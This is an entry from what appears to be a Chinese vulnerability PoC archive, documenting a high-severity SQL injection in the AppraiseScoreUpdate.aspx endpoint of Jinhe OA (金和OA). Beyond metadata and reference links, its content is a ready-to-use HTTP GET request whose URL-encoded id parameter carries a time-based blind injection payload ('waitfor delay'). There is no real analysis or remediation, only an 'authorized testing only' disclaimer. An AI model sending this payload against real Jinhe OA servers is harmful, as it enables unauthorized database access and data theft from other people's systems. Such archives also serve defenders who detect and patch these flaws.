---
title: 金和OA AppraiseScoreUpdate.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-10-23'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1981325356392648704
biupoc_url: https://poc.biu.life/ti/4ToisXS8blEWNKurBUNzSWGVBTSIMoLzzmVakcOoPoHOeaIXdBiZZR965Ro0gRqMMeZtrdpuZ-Oz7sQWIBf0u2lG98yZ-ppQPZg
references:
- https://www.ddpoc.com/DVB-2024-7636.html
- https://mrxn.net/jswz/jhsoft-AppraiseScoreUpdate-sqli.html
- https://rivers.chaitin.cn/blog/cqj60n90lnedo7thpt5g
- https://cn-sec.com/archives/2999796.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
---

# 金和OA AppraiseScoreUpdate.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4ToisXS8blEWNKurBUNzSWGVBTSIMoLzzmVakcOoPoHOeaIXdBiZZR965Ro0gRqMMeZtrdpuZ-Oz7sQWIBf0u2lG98yZ-ppQPZg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-10-23
- **PoC 状态**：Public

## 描述

金和OA AppraiseScoreUpdate.aspx SQL注入漏洞

## PoC

```http
GET /c6/Jhsoft.Web.Appraise/AppraiseScoreUpdate.aspx/?id=%31%27%77%61%69%74%66%6f%72%20%64%65%6c%61%79%20%27%30%3a%30%3a%35%27%2d%2d HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
```

独立文件：[`pocs/2025/2025_金和oa-appraisescoreupdate-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-appraisescoreupdate-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1981325356392648704
- https://www.ddpoc.com/DVB-2024-7636.html
- https://mrxn.net/jswz/jhsoft-AppraiseScoreUpdate-sqli.html
- https://rivers.chaitin.cn/blog/cqj60n90lnedo7thpt5g
- https://cn-sec.com/archives/2999796.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
